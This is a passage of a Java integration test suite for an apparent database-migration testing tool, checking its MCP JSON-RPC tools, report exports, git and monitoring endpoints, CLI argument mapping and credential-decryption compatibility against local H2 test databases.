                restTemplate.exchange(baseUrl() + "/mcp", HttpMethod.GET, new HttpEntity<String>(mcpHeaders), String.class);
        assertEquals(HttpStatus.METHOD_NOT_ALLOWED, getMcpResp.getStatusCode());
        assertNotNull(getMcpResp.getHeaders().getFirst(HttpHeaders.ALLOW));

        ResponseEntity<String> delMcpResp =
                restTemplate.exchange(baseUrl() + "/mcp", HttpMethod.DELETE, new HttpEntity<String>(mcpHeaders), String.class);
        assertEquals(HttpStatus.NO_CONTENT, delMcpResp.getStatusCode());

        // 9c. tools/list returns 21 compact core tools by default (26 when compactCatalog=false) with annotations
        ResponseEntity<String> listToolsResp =
                restTemplate.exchange(
                        baseUrl() + "/mcp",
                        HttpMethod.POST,
                        new HttpEntity<String>(G.toJson(jo("jsonrpc", "2.0", "id", 2, "method", "tools/list")), mcpHeaders),
                        String.class);
        JsonArray toolsArr = arr(obj(parse(listToolsResp.getBody()), "result"), "tools");
        assertEquals(21, toolsArr.size());
        assertTrue(toolsArr.get(0).getAsJsonObject().has("annotations"));
        int compactLen = listToolsResp.getBody().length();

        JsonObject fullCatSettings = postApi("mcp/settings", jo("compactCatalog", false));
        assertFalse(b(fullCatSettings, "compactCatalog"));
        assertEquals(26, n(obj(fullCatSettings, "catalogStats"), "exposedTools", 0));
        ResponseEntity<String> fullToolsResp =
                restTemplate.exchange(
                        baseUrl() + "/mcp",
                        HttpMethod.POST,
                        new HttpEntity<String>(G.toJson(jo("jsonrpc", "2.0", "id", 21, "method", "tools/list")), mcpHeaders),
                        String.class);
        assertEquals(26, arr(obj(parse(fullToolsResp.getBody()), "result"), "tools").size());
        assertTrue(compactLen < fullToolsResp.getBody().length());
        postApi("mcp/settings", jo("compactCatalog", true));

        // 9d. get_pending_cases pagination + get_case_detail + get_table_metadata(mode=diff)
        JsonObject pendingCase =
                stateService.saveItem(
                        "cases",
                        jo(
                                "name", "mcp-pending-select",
                                "service", "demo-svc",
                                "path", "mapper/UserMapper.xml",
                                "source", s(s1, "id"),
                                "target", s(s2, "id"),
                                "oldScript", "SELECT id, name FROM users WHERE id=#{id}",
                                "newScript", "SELECT id, name FROM users WHERE id=#{id}",
                                "params", new JsonObject(),
                                "status", "待 AI / 人工补充",
                                "pending", true));

        JsonObject pendingRes = callMcpTool(mcpHeaders, "get_pending_cases", jo("service", "demo-svc", "limit", 5, "offset", 0));
        assertTrue(n(pendingRes, "total", 0) >= 1);
        assertEquals(5, n(pendingRes, "limit", 0));

        JsonObject detailRes = callMcpTool(mcpHeaders, "get_case_detail", jo("caseId", s(pendingCase, "id")));
        assertEquals("mapper/UserMapper.xml", s(detailRes, "path"));
        assertTrue(arr(detailRes, "tables").size() >= 1);
        assertEquals("diff", s(detailRes, "sqlView"));
        assertTrue(b(detailRes, "scriptsIdentical"));
        assertTrue(s(detailRes, "sql").contains("SELECT id, name FROM users"));

        JsonObject detailFullSql =
                callMcpTool(mcpHeaders, "get_case_detail", jo("caseId", s(pendingCase, "id"), "sqlView", "full"));
        assertTrue(s(detailFullSql, "oldScript").contains("SELECT id, name FROM users"));

        // Add an extra column in GaussSim to verify diff-first table metadata
        try (Connection c2 = DriverManager.getConnection(gauUrl, "sa", "");
                Statement st2 = c2.createStatement()) {
            st2.execute("ALTER TABLE users ADD COLUMN extra_col VARCHAR(20)");
        }
        JsonObject metaDiff =
                callMcpTool(mcpHeaders, "get_table_metadata", jo("caseId", s(pendingCase, "id"), "refresh", true));
        assertEquals("diff", s(metaDiff, "mode"));
        assertEquals(1, arr(metaDiff, "onlyInGauss").size());
        assertTrue(arr(metaDiff, "commonColumns").size() >= 3);

        // 9d2. get_case_detail(includeMeta=true) defaults metaMode=referenced, and supports metaMode=diff
        JsonObject detailWithMeta =
                callMcpTool(mcpHeaders, "get_case_detail", jo("caseId", s(pendingCase, "id"), "includeMeta", true));
        assertTrue(detailWithMeta.has("tableMetadata"));
        assertEquals("referenced", s(obj(detailWithMeta, "tableMetadata"), "mode"));
        assertTrue(arr(obj(detailWithMeta, "tableMetadata"), "referencedColumns").size() >= 2);
        JsonObject detailWithMetaDiff =
                callMcpTool(
                        mcpHeaders,
                        "get_case_detail",
                        jo("caseId", s(pendingCase, "id"), "includeMeta", true, "metaMode", "diff"));
        assertEquals("diff", s(obj(detailWithMetaDiff, "tableMetadata"), "mode"));
        assertEquals(1, arr(obj(detailWithMetaDiff, "tableMetadata"), "onlyInGauss").size());

        // 9d3. compare_ad_hoc_sql runs SELECT rewrite in memory without polluting runs table
        int runsCountBeforeSandbox = stateService.listItems("runs").size();
        JsonObject sandboxPass =
                callMcpTool(
                        mcpHeaders,
                        "compare_ad_hoc_sql",
                        jo(
                                "caseId", s(passCase, "id"),
                                "newScript", "SELECT id, name FROM users WHERE id = #{id}"));
        assertEquals("执行通过", s(sandboxPass, "status"));
        assertEquals(1, n(sandboxPass, "oracleCount", 0));
        assertEquals(1, n(sandboxPass, "gaussCount", 0));
        assertEquals(runsCountBeforeSandbox, stateService.listItems("runs").size(),
                "compare_ad_hoc_sql must not write to runs table");

        // 9d4. run_dml_rollback tests real DML on dual H2 with forced commit=false (0 DB mutation, 0 runs pollution)
        // Note: users has extra_col on GaussSim from the metadata test above, so compareOptions.ignoreColumns verifies option forwarding too!
        JsonObject rollbackDmlCase =
                stateService.saveItem(
                        "cases",
                        jo(
                                "name", "mcp-dml-rollback",
                                "service", "demo-svc",
                                "source", s(s1, "id"),
                                "target", s(s2, "id"),
                                "oldScript", "UPDATE users SET status=#{st} WHERE id=#{id}",
                                "newScript", "UPDATE users SET status=#{st} WHERE id=#{id}",
                                "params", jo("st", 9, "id", 10),
                                "status", "待验证",
                                "pending", true));
        JsonObject rbRes =
                callMcpTool(
                        mcpHeaders,
                        "run_dml_rollback",
                        jo(
                                "caseId", s(rollbackDmlCase, "id"),
                                "values", jo("st", 8, "id", 10),
                                "compareOptions", jo("ignoreColumns", Collections.singletonList("EXTRA_COL"))));
        assertEquals("回滚", s(rbRes, "mode"));
        assertEquals("测试通过", s(rbRes, "status"));
        assertEquals(1, n(rbRes, "oracleAffected", 0));
        assertEquals(1, n(rbRes, "gaussAffected", 0));
        assertFalse(b(rbRes, "oracleCommitted"));
        assertFalse(b(rbRes, "gaussCommitted"));
        assertEquals(runsCountBeforeSandbox, stateService.listItems("runs").size(),
                "run_dml_rollback must not write to runs table");
        // Verify real H2 row status remained 0 (rolled back!) on both sides
        try (Connection c1Check = DriverManager.getConnection(oraUrl, "sa", "");
                Statement st1 = c1Check.createStatement();
                java.sql.ResultSet rs1 = st1.executeQuery("SELECT status FROM users WHERE id=10")) {
            assertTrue(rs1.next());
            assertEquals(0, rs1.getInt(1), "Oracle H2 row must remain unchanged after rollback");
        }
        try (Connection c2Check = DriverManager.getConnection(gauUrl, "sa", "");
                Statement st2 = c2Check.createStatement();
                java.sql.ResultSet rs2 = st2.executeQuery("SELECT status FROM users WHERE id=10")) {
            assertTrue(rs2.next());
            assertEquals(0, rs2.getInt(1), "Gauss H2 row must remain unchanged after rollback");
        }

        // 9d5. JSON-RPC 2.0 Batch Array over real HTTP /mcp
        ResponseEntity<String> httpBatchResp =
                restTemplate.exchange(
                        baseUrl() + "/mcp",
                        HttpMethod.POST,
                        new HttpEntity<String>(
                                "[{\"jsonrpc\":\"2.0\",\"id\":101,\"method\":\"ping\"},"
                                        + "{\"jsonrpc\":\"2.0\",\"method\":\"notifications/initialized\"},"
                                        + "{\"jsonrpc\":\"2.0\",\"id\":102,\"method\":\"tools/call\",\"params\":{\"name\":\"get_case_detail\",\"arguments\":{\"caseId\":\""
                                        + s(passCase, "id")
                                        + "\"}}}]",
                                mcpHeaders),
                        String.class);
        assertEquals(HttpStatus.OK, httpBatchResp.getStatusCode());
        JsonArray httpBatchArr = parseElement(httpBatchResp.getBody()).getAsJsonArray();
        assertEquals(2, httpBatchArr.size());
        assertEquals(101, n(httpBatchArr.get(0).getAsJsonObject(), "id", 0));
        assertEquals(102, n(httpBatchArr.get(1).getAsJsonObject(), "id", 0));

        // 9e. validate_test_parameters auto-saves ready idempotent draft -> supports runImmediately=true
        int caseCountBefore = stateService.listItems("cases").size();
        JsonObject val1 =
                callMcpTool(
                        mcpHeaders,
                        "validate_test_parameters",
                        jo("caseId", s(pendingCase, "id"), "values", jo("id", 10), "runImmediately", true));
        assertTrue(b(val1, "valid"));
        assertTrue(b(val1, "readyToRun"));
        assertEquals("执行通过", s(obj(val1, "run"), "status"));
        String draftId1 = s(val1, "draftId");
        assertFalse(draftId1.isEmpty());

        // Second validation on same caseId reuses the exact same draftId (no draft spam!)
        JsonObject val2 =
                callMcpTool(
                        mcpHeaders,
                        "validate_test_parameters",
                        jo("caseId", s(pendingCase, "id"), "values", jo("id", 20)));
        assertEquals(draftId1, s(val2, "draftId"));
        assertEquals(s(pendingCase, "id"), draftId1);
        assertEquals(caseCountBefore, stateService.listItems("cases").size());
        JsonObject miss = callMcpTool(mcpHeaders, "validate_test_parameters",
                jo("caseId", draftId1, "values", jo("id", 99999)));
        assertFalse(b(miss, "valid"));
        assertEquals(20, n(obj(stateService.getItem("cases", draftId1), "params"), "id", -1));

        assertTrue(b(miss, "bothEmpty"));
        JsonObject decision = callMcpTool(mcpHeaders, "mark_case_status",
                jo("caseId", draftId1, "decision", "已忽略", "note", "demo"));
        assertEquals(1, n(decision, "updated", 0));
        assertEquals("已忽略", s(stateService.getItem("cases", draftId1), "review"));
        callMcpTool(mcpHeaders, "mark_case_status", jo("caseId", draftId1, "decision", "恢复", "note", "demo"));
        assertEquals(2, arr(stateService.getItem("cases", draftId1), "reviewHistory").size());
        // Execute batch run_select_tests with draftId1 and diffCase
        JsonArray batchCaseIds = new JsonArray();
        batchCaseIds.add(draftId1);
        batchCaseIds.add(s(diffCase, "id"));
        JsonObject batchRunRes = callMcpTool(mcpHeaders, "run_select_tests", jo("caseIds", batchCaseIds));
        assertEquals(2, n(batchRunRes, "total", 0));
        assertEquals(1, n(batchRunRes, "passed", 0));
        assertEquals(1, n(batchRunRes, "review", 0));

        // 9f. analyze_failed_cases defaults to view="clusters" and supports view="items" with diffSamples
        JsonObject failClusters = callMcpTool(mcpHeaders, "analyze_failed_cases", jo("limit", 10));
        assertEquals("clusters", s(failClusters, "view"));
        assertTrue(obj(failClusters, "summaryByCategory").size() >= 1);
        assertTrue(arr(failClusters, "clusters").size() >= 1);

        JsonObject failAnalysis =
                callMcpTool(mcpHeaders, "analyze_failed_cases", jo("view", "items", "limit", 10));
        assertEquals("items", s(failAnalysis, "view"));
        assertTrue(obj(failAnalysis, "summaryByCategory").size() >= 1);
        assertTrue(arr(failAnalysis, "items").size() >= 1);
        String failJson = G_COMPACT.toJson(failAnalysis);
        assertTrue(failJson.contains("diffSamples"), "MCP failure analysis should expose diffSamples for AI diagnosis");

        // 9g. Validation error message is clear (not swallowed) & budget guard enforces maxResponseChars
        ResponseEntity<String> badArgResp =
                restTemplate.exchange(
                        baseUrl() + "/mcp",
                        HttpMethod.POST,
                        new HttpEntity<String>(
                                G.toJson(
                                        jo(
                                                "jsonrpc", "2.0",
                                                "id", 99,
                                                "method", "tools/call",
                                                "params", jo("name", "get_case_detail", "arguments", new JsonObject()))),
                                mcpHeaders),
                        String.class);
        JsonObject badArgResult = obj(parse(badArgResp.getBody()), "result");
        assertTrue(b(badArgResult, "isError"));
        String errText = s(arr(badArgResult, "content").get(0).getAsJsonObject(), "text");
        assertTrue(errText.contains("缺少参数 caseId"), "Validation error must preserve clear reason: " + errText);

        postApi("mcp/settings", jo("maxResponseChars", 2000));
        JsonObject hugeCase =
                stateService.saveItem(
                        "cases",
                        jo(
                                "name", "huge-sql-case",
                                "source", s(s1, "id"),
                                "target", s(s2, "id"),
                                "oldScript", "SELECT /* " + repeatStr("X", 2500) + " */ id FROM users",
                                "newScript", "SELECT /* " + repeatStr("Y", 2500) + " */ id FROM users",
                                "params", new JsonObject(),
                                "status", "参数已就绪",
                                "pending", false));
        JsonObject budgeted = callMcpTool(mcpHeaders, "get_case_detail", jo("caseId", s(hugeCase, "id")));
        assertTrue(b(budgeted, "truncated"));
        assertTrue(G_COMPACT.toJson(budgeted).length() <= 2000);
        postApi("mcp/settings", jo("maxResponseChars", 12000));

        verifyDraftWorkflow(mcpHeaders, s1, s2);

        // 10. All 4 report exports + HTTP format validation / case-insensitive / charset
        JsonArray expIds = new JsonArray();
        expIds.add(s(passRun, "id"));
        for (String fmt : new String[] {"xlsx", "pdf", "html", "json"}) {
            byte[] bytes = reportService.generateReport(fmt, jo("ids", expIds));
            assertTrue(bytes.length > 50, "Report too small for " + fmt);
        }

        HttpHeaders reportHeaders = new HttpHeaders();
        reportHeaders.setContentType(MediaType.APPLICATION_JSON);
        ResponseEntity<String> badFmtResp =
                restTemplate.exchange(
                        baseUrl() + "/api/report/csv",
                        HttpMethod.POST,
                        new HttpEntity<String>(G.toJson(jo()), reportHeaders),
                        String.class);
        assertEquals(HttpStatus.BAD_REQUEST, badFmtResp.getStatusCode());
        assertEquals("格式不支持", s(parse(badFmtResp.getBody()), "error"));

        ResponseEntity<String> jsonReportResp =
                restTemplate.exchange(
                        baseUrl() + "/api/report/JSON",
                        HttpMethod.POST,
                        new HttpEntity<String>(G.toJson(jo("ids", expIds)), reportHeaders),
                        String.class);
        assertEquals(HttpStatus.OK, jsonReportResp.getStatusCode());
        assertEquals("application/json;charset=utf-8", jsonReportResp.getHeaders().getFirst(HttpHeaders.CONTENT_TYPE));
        assertEquals(
                "attachment; filename=migration-report.json",
                jsonReportResp.getHeaders().getFirst(HttpHeaders.CONTENT_DISPOSITION));

        // 11. Open POST to /api/branches and /api/commits on a git repo (worktree-safe)
        String gitRepoPath;
        if (Files.isDirectory(Paths.get(".git"))) {
            gitRepoPath = new File(".").getAbsolutePath();
        } else {
            Path tempRepo = tempRoot.resolve("it-git-repo");
            Files.createDirectories(tempRepo);
            try (Git git = Git.init().setDirectory(tempRepo.toFile()).setInitialBranch("main").call()) {
                Files.write(tempRepo.resolve("README.md"), "test".getBytes(StandardCharsets.UTF_8));
                git.add().addFilepattern(".").call();
                git.commit().setAuthor("Tester", "tester@corp.local").setMessage("init").call();
            }
            gitRepoPath = tempRepo.toAbsolutePath().toString();
        }
        HttpHeaders h = new HttpHeaders();
        h.setContentType(MediaType.APPLICATION_JSON);
        ResponseEntity<String> branchesResp =
                restTemplate.exchange(
                        baseUrl() + "/api/branches",
                        HttpMethod.POST,
                        new HttpEntity<String>(G.toJson(jo("path", gitRepoPath)), h),
                        String.class);
        assertEquals(HttpStatus.OK, branchesResp.getStatusCode());
        JsonArray branches = parseElement(branchesResp.getBody()).getAsJsonArray();
        assertTrue(branches.size() >= 1);

        ResponseEntity<String> commitsResp =
                restTemplate.exchange(
                        baseUrl() + "/api/commits",
                        HttpMethod.POST,
                        new HttpEntity<String>(G.toJson(jo("path", gitRepoPath)), h),
                        String.class);
        assertEquals(HttpStatus.OK, commitsResp.getStatusCode());
        JsonArray commits = parseElement(commitsResp.getBody()).getAsJsonArray();
        assertTrue(commits.size() >= 1);
        assertTrue(commits.get(0).getAsJsonObject().has("parents"));

        // 11b. MCP list_git_commits defaults includeBranches=false and returns branches when includeBranches=true
        stateService.saveItem(
                "repos",
                jo("name", "  it-git-svc  ", "project", "demo", "path", gitRepoPath, "source", s(s1, "id"), "target", s(s2, "id")));
        JsonObject mcpGitCommits =
                callMcpTool(mcpHeaders, "list_git_commits", jo("service", "it-git-svc", "limit", 5));
        assertEquals("it-git-svc", s(mcpGitCommits, "service"));
        assertFalse(mcpGitCommits.has("branches"), "Default list_git_commits must omit branches to save tokens");
        assertTrue(arr(mcpGitCommits, "commits").size() >= 1);
        assertFalse(s(arr(mcpGitCommits, "commits").get(0).getAsJsonObject(), "shortId").isEmpty());
        assertTrue(
                s(arr(mcpGitCommits, "commits").get(0).getAsJsonObject(), "time").endsWith("Z"),
                "MCP commit time should be ISO-8601 UTC");
        JsonObject mcpGitWithBranches =
                callMcpTool(
                        mcpHeaders,
                        "list_git_commits",
                        jo("service", "it-git-svc", "limit", 5, "includeBranches", true));
        assertTrue(arr(mcpGitWithBranches, "branches").size() >= 1);

        // 12. Open POST to /api/cleanup
        int runsBeforeCleanup = stateService.listItems("runs").size();
        assertTrue(runsBeforeCleanup > 2);
        JsonObject cleanupResp = postApi("cleanup", jo("keep", 2, "days", 0));
        assertEquals(runsBeforeCleanup - 2, n(cleanupResp, "removed", -1));
        assertEquals(2, arr(obj(cleanupResp, "state"), "runs").size());

        // 13. System resource & connection pool monitor endpoints (including MCP caches stats)
        JsonObject sysInfo = postApi("system/info", new JsonObject());
        assertEquals("0.10.0", s(sysInfo, "version"));
        assertFalse(s(sysInfo, "dataDir").isEmpty());
        assertTrue(n(sysInfo, "heapMaxMb", 0) > 0);
        assertTrue(n(sysInfo, "threadCount", 0) > 0);
        assertTrue(n(obj(sysInfo, "poolSummary"), "poolCount", 0) >= 1);
        assertTrue(sysInfo.has("caches") && sysInfo.get("caches").isJsonObject());
        assertEquals(21, n(obj(sysInfo, "caches"), "mcpCatalogTools", 0));
        assertTrue(b(obj(sysInfo, "caches"), "mcpCompactCatalog"));

        JsonObject poolsSnap = postApi("system/pools", new JsonObject());
        assertTrue(b(obj(poolsSnap, "controlPlane"), "initialized"));
        assertTrue(arr(poolsSnap, "datasources").size() >= 2);
        boolean foundInitializedDs = false;
        for (int i = 0; i < arr(poolsSnap, "datasources").size(); i++) {
            JsonObject dsPool = arr(poolsSnap, "datasources").get(i).getAsJsonObject();
            if (s(s1, "id").equals(s(dsPool, "datasourceId"))) {
                foundInitializedDs = b(dsPool, "initialized");
            }
        }
        assertTrue(foundInitializedDs, "Datasource s1 pool should be active/initialized");

        JsonObject afterEvict = postApi("system/pools/evict", jo("id", s(s1, "id")));
        for (int i = 0; i < arr(afterEvict, "datasources").size(); i++) {
            JsonObject dsPool = arr(afterEvict, "datasources").get(i).getAsJsonObject();
            if (s(s1, "id").equals(s(dsPool, "datasourceId"))) {
                assertFalse(b(dsPool, "initialized"), "Evicted pool should return to standby");
            }
        }
    }

    private void verifyBatchDmlReport(JsonObject template) throws Exception {
        JsonObject item = template.deepCopy();
        item.remove("id");
        item.addProperty("name", "batch-dml-difference");
        item.addProperty("oldScript", "UPDATE users SET status=11 WHERE id=10");
        item.addProperty("newScript", "UPDATE users SET status=12 WHERE id=10");
        JsonObject saved = stateService.saveItem("cases", item);
        JsonObject job = postApi("start", jo("type", "执行", "confirmWrite", true,
                "ids", Collections.singletonList(s(saved, "id"))));
        JsonObject task = jo();
        for (int i = 0; i < 100; i++) {
            task = obj(postApi("logs", jo("id", s(job, "id"))), "task");
            if ("完成".equals(s(task, "state"))) break;
            Thread.sleep(100);
        }
        assertEquals("完成", s(task, "state"));
        assertEquals(0, n(task, "passed", -1));
        assertEquals(1, n(task, "review", -1), task.toString());
        JsonObject run = stateService.listItems("runs").stream()
                .filter(r -> s(job, "id").equals(s(r, "batch"))).findFirst().get();
        assertEquals("数据差异", s(run, "status"));
        JsonObject req = jo("ids", Collections.singletonList(s(run, "id")));
        String report = new String(reportService.generateReport("json", req), StandardCharsets.UTF_8);
        JsonObject exported = parseElement(report).getAsJsonArray().get(0).getAsJsonObject();
        assertEquals("数据差异", s(exported, "status"));
        assertEquals("数据差异", s(exported, "difference"));
    }

    private JsonObject callMcpTool(HttpHeaders headers, String toolName, JsonObject arguments) {
        ResponseEntity<String> resp =
                restTemplate.exchange(
                        baseUrl() + "/mcp",
                        HttpMethod.POST,
                        new HttpEntity<String>(
                                G.toJson(
                                        jo(
                                                "jsonrpc", "2.0",
                                                "id", 10,
                                                "method", "tools/call",
                                                "params", jo("name", toolName, "arguments", arguments))),
                                headers),
                        String.class);
        assertEquals(HttpStatus.OK, resp.getStatusCode(), "MCP HTTP failed for " + toolName);
        assertFalse(resp.getBody().contains("\n  "), "MCP payload must stay compact for " + toolName);
        JsonObject result = obj(parse(resp.getBody()), "result");
        assertFalse(b(result, "isError"), "MCP tool error for " + toolName + ": " + resp.getBody());
        String text = s(arr(result, "content").get(0).getAsJsonObject(), "text");
        return parse(text);
    }

    private static String repeatStr(String s, int times) {
        StringBuilder sb = new StringBuilder(s.length() * times);
        for (int i = 0; i < times; i++) {
            sb.append(s);
        }
        return sb.toString();
    }

    @Test
    void cliArgsMappingCryptoPlaintextLegacyDecryptAndJsonUtilSafety() throws Exception {
        // 1. CLI --data= & --migration.data= mapping
        List<String> mappedData =
                MigrationTesterApplication.translateCliArgs(
                        new String[] {"--port=18089", "--bind=127.0.0.1", "--data=/tmp/custom data"});
        assertTrue(mappedData.contains("--server.port=18089"));
        assertTrue(mappedData.contains("--server.address=127.0.0.1"));
        assertTrue(mappedData.contains("--migration.data-dir=/tmp/custom data"));

        List<String> mappedLegacy =
                MigrationTesterApplication.translateCliArgs(
                        new String[] {"--migration.data=/var/mig-data"});
        assertTrue(mappedLegacy.contains("--migration.data-dir=/var/mig-data"));
        assertTrue(mappedLegacy.contains("--server.address=0.0.0.0"));

        // Verify DataDirInitializer is registered exactly once via META-INF/spring.factories
        SpringApplication probeApp = new SpringApplication(MigrationTesterApplication.class);
        long initCount =
                probeApp.getInitializers().stream()
                        .filter(i -> i instanceof DataDirInitializer)
                        .count();
        assertEquals(1L, initCount, "DataDirInitializer must be registered exactly once");

        // 2. CryptoService: plaintext write without creating local.key + legacy AES-GCM decrypt compatibility
        Path cryptoDir = Files.createTempDirectory("dmt-crypto-test-");
        MigrationProperties cryptoProps = new MigrationProperties();
        cryptoProps.setDataDir(cryptoDir.toString());
        CryptoService cs = new CryptoService(cryptoProps);

        assertEquals("plain#Pass=123", cs.encrypt("plain#Pass=123"));
        assertEquals("", cs.encrypt(null));
        assertFalse(
                Files.exists(cryptoDir.resolve("local.key")),
                "CryptoService must NEVER auto-create local.key");
        assertEquals("plain#Pass=123", cs.decrypt("plain#Pass=123"));
        assertEquals("", cs.decrypt(null));
        assertEquals("", cs.decrypt(""));

        // Write a legacy 16-byte local.key and encrypt a password with old AES-GCM format
        byte[] legacyKey = new byte[16];
        new SecureRandom().nextBytes(legacyKey);
        Files.write(cryptoDir.resolve("local.key"), legacyKey);

        byte[] iv = new byte[12];
        new SecureRandom().nextBytes(iv);
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(
                Cipher.ENCRYPT_MODE,
                new SecretKeySpec(legacyKey, "AES"),
                new GCMParameterSpec(128, iv));
        byte[] enc = cipher.doFinal("LegacySecret!2026".getBytes(StandardCharsets.UTF_8));
        ByteArrayOutputStream baos = new ByteArrayOutputStream(iv.length + enc.length);
        baos.write(iv);
        baos.write(enc);
        String legacyCiphertext = Base64.getEncoder().encodeToString(baos.toByteArray());

        assertEquals("LegacySecret!2026", cs.decrypt(legacyCiphertext));
        // Plaintext stored after upgrade still passes through verbatim even when local.key exists
        assertEquals("NewPlaintextPass", cs.decrypt("NewPlaintextPass"));
        assertEquals("shortB64==", cs.decrypt("shortB64=="));

        // 3. JsonUtil: disableHtmlEscaping & strict type safety
        String serialized = G_COMPACT.toJson(jo("sql", "WHERE ID=900 AND a < 10 AND b > 1 AND c = 'x&y'"));
        assertTrue(serialized.contains("ID=900"));
        assertTrue(serialized.contains("a < 10"));
        assertTrue(serialized.contains("b > 1"));
        assertTrue(serialized.contains("'x&y'"));
        assertFalse(serialized.contains("\\u003d"));
        assertFalse(serialized.contains("\\u003c"));
        assertFalse(serialized.contains("\\u003e"));

        JsonObject badTypes = parse("{\"id\":{},\"flag\":[],\"num\":{}}");
        IllegalArgumentException exS =
                assertThrows(IllegalArgumentException.class, () -> s(badTypes, "id"));
        assertTrue(exS.getMessage().contains("字段类型无效: id"));
        IllegalArgumentException exB =
                assertThrows(IllegalArgumentException.class, () -> b(badTypes, "flag"));
        assertTrue(exB.getMessage().contains("字段类型无效: flag"));
        IllegalArgumentException exN =
                assertThrows(IllegalArgumentException.class, () -> n(badTypes, "num", 10));
        assertTrue(exN.getMessage().contains("字段类型无效: num"));
        assertThrows(IllegalArgumentException.class, () -> parse("[1,2,3]"));
    }
}
